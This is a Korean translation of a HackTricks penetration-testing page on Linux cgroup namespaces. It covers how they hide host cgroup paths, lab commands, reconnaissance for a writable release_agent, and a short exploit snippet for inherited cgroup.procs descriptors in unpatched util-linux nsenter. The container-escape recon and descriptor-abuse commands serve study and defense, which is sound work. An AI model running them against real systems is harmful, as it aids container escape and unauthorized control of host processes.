# <span class="translation-source-anchor" id="cgroup-namespace"></span>cgroup 네임스페이스

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

cgroup 네임스페이스는 cgroup을 대체하지 않으며, 그 자체로 리소스 제한을 적용하지도 않습니다. 대신 프로세스에 **cgroup 계층 구조가 표시되는 방식**을 바꿉니다. 즉, 표시되는 cgroup 경로 정보를 가상화해 워크로드가 호스트의 전체 계층 구조가 아니라 컨테이너 범위의 뷰를 보도록 합니다.

이는 주로 가시성과 정보 노출을 줄이기 위한 기능입니다. 환경을 독립적으로 보이게 하고 호스트의 cgroup 구성에 관한 정보 노출을 줄이는 데 도움이 됩니다. 대수롭지 않게 들릴 수 있지만, 호스트 구조가 불필요하게 노출되면 정찰에 도움이 되고 환경에 의존하는 익스플로잇 체인을 단순화할 수 있으므로 여전히 중요합니다.

## <span class="translation-source-anchor" id="operation"></span>작동 방식

전용 cgroup 네임스페이스가 없으면 프로세스가 호스트 기준 cgroup 경로를 볼 수 있어, 유용한 수준을 넘어 시스템 계층 구조가 더 많이 노출될 수 있습니다. 전용 cgroup 네임스페이스가 있으면 `/proc/self/cgroup` 및 관련 정보가 컨테이너 자체 뷰에 더 국한됩니다. 이는 워크로드에 더 깔끔하고 호스트 정보가 덜 드러나는 환경을 제공하려는 최신 런타임 스택에서 특히 유용합니다.

가상화는 `/proc/<pid>/mountinfo`뿐 아니라 `/proc/<pid>/cgroup`에도 영향을 미칩니다. 다른 cgroup 네임스페이스 관점에서 다른 프로세스를 읽으면, 네임스페이스 루트 바깥의 경로 앞에 `../` 구성 요소가 표시됩니다. 이는 위임된 하위 트리보다 상위 경로를 보고 있다는 유용한 단서입니다. 실습 및 권한 획득 후 분석에서 유용한 세부 사항은, 새로 만든 cgroup 네임스페이스에서 `mountinfo`에 새 루트가 제대로 반영되려면 대개 해당 네임스페이스 내부에서 **cgroupfs를 다시 마운트해야 한다**는 점입니다. 그렇지 않으면 `/..`와 같은 마운트 루트가 계속 보일 수 있습니다. 이는 네임스페이스 자체는 이미 바뀌었지만 상속된 마운트에는 여전히 조상 루트를 기준으로 한 뷰가 노출되고 있음을 뜻합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>실습

다음 명령으로 cgroup 네임스페이스를 확인할 수 있습니다:

```bash
sudo unshare --cgroup --mount --fork bash
cat /proc/self/cgroup
cat /proc/self/mountinfo | grep cgroup
ls -l /proc/self/ns/cgroup
```

`mountinfo`에 새 cgroup 네임스페이스 루트가 더 명확하게 표시되도록 하려면 새 네임스페이스 내부에서 cgroup 파일 시스템을 다시 마운트한 뒤 다시 비교하세요:

```bash
mount --make-rslave /
umount /sys/fs/cgroup 2>/dev/null
mount -t cgroup2 none /sys/fs/cgroup 2>/dev/null
cat /proc/self/mountinfo | grep cgroup
```

그리고 다음 명령으로 런타임 동작을 비교하세요:

```bash
docker run --rm debian:stable-slim cat /proc/self/cgroup
docker run --rm --cgroupns=host debian:stable-slim cat /proc/self/cgroup
```

이 변경은 cgroup 제어가 적용되는지 여부가 아니라, 주로 프로세스에 무엇이 보이는지에 관한 것입니다.

## <span class="translation-source-anchor" id="security-impact"></span>보안 영향

cgroup 네임스페이스는 **가시성 강화 계층**으로 이해하는 것이 가장 좋습니다. 컨테이너에 쓰기 가능한 cgroup 마운트, 광범위한 capability 또는 위험한 cgroup v1 환경이 있다면 이것만으로는 탈출을 막을 수 없습니다. 하지만 호스트 cgroup 네임스페이스가 공유되면 프로세스가 시스템 구성 방식에 관해 더 많은 정보를 알아내며, 호스트 기준 cgroup 경로를 다른 관찰 정보와 연계하기도 더 쉬워질 수 있습니다.

**cgroup v2**에서는 위임 규칙이 더 엄격하므로 네임스페이스가 조금 더 중요해지기 시작합니다. 계층을 `nsdelegate`로 마운트하면 커널은 cgroup 네임스페이스를 위임 경계로 취급합니다. 상위 제어 파일은 위임받은 사용자가 접근할 수 없도록 유지되어야 하며, 네임스페이스 루트에서의 쓰기는 `cgroup.procs`, `cgroup.threads`, `cgroup.subtree_control`처럼 위임에 안전한 파일로 제한됩니다.<sup>[[2]](#references)</sup> 그렇다고 네임스페이스 자체가 탈출 수단이 되는 것은 아니지만, 침해된 워크로드가 살펴볼 수 있는 항목과 안전하게 하위 cgroup을 만들 수 있는 위치가 달라집니다.

따라서 이 네임스페이스가 컨테이너 탈출 분석 글에서 주로 다뤄지는 주제는 아니더라도, 호스트 정보 노출을 최소화하고 cgroup 위임을 제한하려는 전반적인 목표에는 여전히 기여합니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

당장 악용할 수 있는 가치는 대부분 정찰에 있습니다. 호스트 cgroup 네임스페이스를 공유한다면, 보이는 경로를 비교하고 호스트 정보를 드러내는 계층 세부 정보를 찾아보세요:

```bash
readlink /proc/self/ns/cgroup
cat /proc/self/cgroup
cat /proc/1/cgroup 2>/dev/null
cat /proc/self/mountinfo | grep cgroup
```

쓰기 가능한 cgroup 경로도 노출되어 있다면, 해당 경로의 가시성을 위험한 레거시 인터페이스 검색과 결합하세요:

```bash
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
```

네임스페이스 자체만으로 즉시 탈출하는 경우는 드물지만, cgroup 기반 악용 기법을 시험하기 전에 환경을 파악하는 데 도움이 되는 경우가 많습니다.

간단히 런타임 상태를 확인하면 공격 경로의 우선순위를 정하는 데도 도움이 됩니다. Docker는 `--cgroupns=host|private`를 제공하고, Podman은 `host`, `private`, `container:<id>`, `ns:<path>`를 지원합니다. 특히 Podman의 기본값은 대개 **cgroup v1에서는 `host`** , **cgroup v2에서는 `private`** 입니다. 따라서 전체 OCI 설정을 살펴보기도 전에 cgroup 버전만 확인해도 어떤 네임스페이스 설정일 가능성이 높은지 알 수 있습니다.

### <span class="translation-source-anchor" id="modern-v2-recon-is-this-a-delegated-subtree"></span>최신 v2 정찰: 위임된 하위 트리인가?

최신 호스트에서는 `release_agent`보다 현재 프로세스가 중첩 그룹을 만들 수 있을 만큼 충분한 가시성이나 쓰기 권한이 있는 위임된 **cgroup v2** 하위 트리에 있는지가 핵심 질문인 경우가 많습니다:

```bash
stat -fc %T /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null
cat /sys/fs/cgroup/cgroup.subtree_control 2>/dev/null
cat /sys/fs/cgroup/cgroup.events 2>/dev/null
```

다음과 같이 해석하면 유용합니다:

- `cgroup2fs`는 통합 v2 계층에 있다는 뜻이므로, v1 전용인 기존 `release_agent` 연쇄를 우선 의심하지 않아도 됩니다.
- `cgroup.controllers`는 상위 항목에서 사용할 수 있는 컨트롤러를 보여 주며, 따라서 현재 하위 트리가 자식 항목에 제공할 수 있는 기능을 파악하는 데 도움이 됩니다.
- `cgroup.subtree_control`은 하위 항목에 실제로 활성화된 컨트롤러를 보여 줍니다.
- `cgroup.events`는 `populated=0/1`을 노출하므로 하위 트리가 비었는지 확인하는 데 유용하지만, v1의 `release_agent`처럼 호스트에서 코드를 실행하는 수단은 **아닙니다** .

다른 프로세스의 네임스페이스를 직접 살펴볼 수 있을 만큼 권한이 있다면 다음 명령으로 뷰를 비교하세요:

```bash
nsenter -t <pid> -C -- bash
readlink /proc/self/ns/cgroup
cat /proc/self/cgroup
```

### <span class="translation-source-anchor" id="inherited-cgroup-v2-migration-descriptors"></span>상속된 cgroup v2 마이그레이션 파일 디스크립터

**더 높은 권한을 가진 프로세스가 연 `cgroup.procs` 쓰기 가능 파일 디스크립터는** 자격 증명이 바뀐 뒤에도 마이그레이션 권한을 유지할 수 있습니다. 비공개 cgroup 네임스페이스를 만들어도 해당 디스크립터는 무효화되지 않습니다. 관리자가 `nsenter --join-cgroup`를 사용해 공격자가 제어하는 네임스페이스에 들어가 그 안에서 프로그램을 실행할 때 이 점을 확인하세요. `nsenter -C`와 달리 `--join-cgroup`는 새 프로세스도 대상의 cgroup으로 이동시킵니다. 패치되지 않은 util-linux에서는 권한을 낮추고 대상 프로그램을 실행한 뒤에도 권한이 높은 상태에서 열어 둔 해당 디스크립터를 계속 사용할 수 있습니다. 커널은 마이그레이션 권한을 확인할 때 작성자의 현재 UID만 보는 것이 아니라 해당 디스크립터에 저장된 파일 개방자의 자격 증명을 확인합니다.<sup>[[3]](#references)[[4]](#references)</sup>

실행된 프로그램에서 먼저 상속된 파일 디스크립터를 찾은 다음, **작성자의 PID 네임스페이스에서 보이는 폐기 가능한 PID**를 대상으로 테스트합니다. 기존 파일 디스크립터에 씁니다. `/proc/self/fd/N` 또는 cgroup 경로를 다시 열면 현재 자격 증명이 사용되므로, 상속된 파일 디스크립터는 작동하더라도 실패할 수 있습니다.<sup>[[3]](#references)</sup>

```bash
for fd in /proc/$$/fd/*; do
  case "$(readlink "$fd" 2>/dev/null)" in
    */cgroup.procs) printf '%s -> %s\n' "${fd##*/}" "$(readlink "$fd")" ;;
  esac
done
# Set FD to an inherited writable cgroup.procs descriptor and PID to a test process.
python3 -c 'import os,sys; os.write(int(sys.argv[1]), (sys.argv[2]+"\n").encode())' "$FD" "$PID"
```

대상이 현재 PID 네임스페이스 밖에 있다면 호스트 측 프로세스가 파일 디스크립터를 전달받고(예: `SCM_RIGHTS`를 통해) 호스트에서 보이는 PID를 제공해야 합니다. 마이그레이션에 성공하면 호스트 프로세스가 대상 cgroup의 리소스 제어 또는 동결 제어를 받게 될 수 있습니다. 이는 호스트 코드 실행이나 자율적인 권한 상승이 **아닙니다** . 권한이 있는 운영자가 파일 디스크립터를 유출하는 헬퍼를 호출해야 합니다.<sup>[[3]](#references)</sup>

`nsdelegate`가 설정된 경우 cgroup v2는 해당 네임스페이스 내부에서 cgroup 네임스페이스 경계를 넘는 마이그레이션을 거부합니다. 따라서 여기서 시연한 경계 간 효과를 얻으려면 호스트 측 릴레이가 필요합니다.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="full-example-shared-cgroup-namespace--writable-cgroup-v1"></span>전체 예시: 공유 cgroup 네임스페이스와 쓰기 가능한 cgroup v1

cgroup 네임스페이스만으로는 대개 탈출하기에 충분하지 않습니다. 실제 권한 상승은 호스트를 드러내는 cgroup 경로와 쓰기 가능한 cgroup v1 인터페이스가 결합될 때 발생합니다:

```bash
cat /proc/self/cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null | head
```

해당 파일에 접근할 수 있고 쓰기도 가능하다면, [cgroups.md](../cgroups.md)의 전체 `release_agent` 악용 절차로 즉시 전환하세요. 컨테이너 내부에서 호스트 코드 실행이 가능합니다.

쓰기 가능한 cgroup 인터페이스가 없다면 영향은 대개 정찰에 한정됩니다.

## <span class="translation-source-anchor" id="checks"></span>점검

이 명령어들은 프로세스에 전용 cgroup 네임스페이스 뷰가 있는지, 아니면 실제로 필요한 것보다 더 많은 호스트 계층 정보를 알아내고 있는지 확인하기 위한 것입니다.

```bash
readlink /proc/self/ns/cgroup       # Namespace identifier for cgroup view
cat /proc/self/cgroup               # Visible cgroup paths from inside the workload
cat /proc/self/mountinfo | grep cgroup
stat -fc %T /sys/fs/cgroup          # cgroup2fs -> v2 unified hierarchy
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null
mount | grep cgroup
```

여기서 주목할 점:

- 네임스페이스 식별자가 관심 있는 호스트 프로세스의 식별자와 일치하면 cgroup 네임스페이스를 공유하고 있을 수 있습니다.
- `/proc/self/cgroup`에 호스트 정보가 드러나는 경로나 `mountinfo`의 조상 루트 기반 항목은 직접 악용할 수 없더라도 정찰에 유용합니다.
- `cgroup2fs`를 사용 중이라면, 기존 v1 기본 요소가 여전히 존재한다고 가정하기보다 위임, 표시되는 컨트롤러, 쓰기 가능한 하위 트리에 주의를 기울이세요.
- cgroup 마운트도 쓰기 가능하다면, 가시성 문제가 훨씬 더 중요해집니다.

cgroup 네임스페이스는 주된 탈출 방지 메커니즘이 아니라 가시성을 강화하는 계층으로 취급해야 합니다. 호스트 cgroup 구조를 불필요하게 노출하면 공격자가 정찰할 수 있는 정보가 늘어납니다.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [cgroup_namespaces(7) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man7/cgroup_namespaces.7.html)
- [2] [Control Group v2 — Linux 커널 문서](https://docs.kernel.org/admin-guide/cgroup-v2.html)
- [3] [nsenter --join-cgroup가 루트 cgroup 마이그레이션 권한을 유출함](https://github.com/util-linux/util-linux/security/advisories/GHSA-55fx-f4gg-cfhj)
- [4] [nsenter: 권한 유출을 방지하려면 조인 후 cgroup.procs fd를 닫으세요](https://github.com/util-linux/util-linux/commit/286dd3ff41526b582ef48830de239dffbaa61f90)
{{#include ../../../../../banners/hacktricks-training.md}}
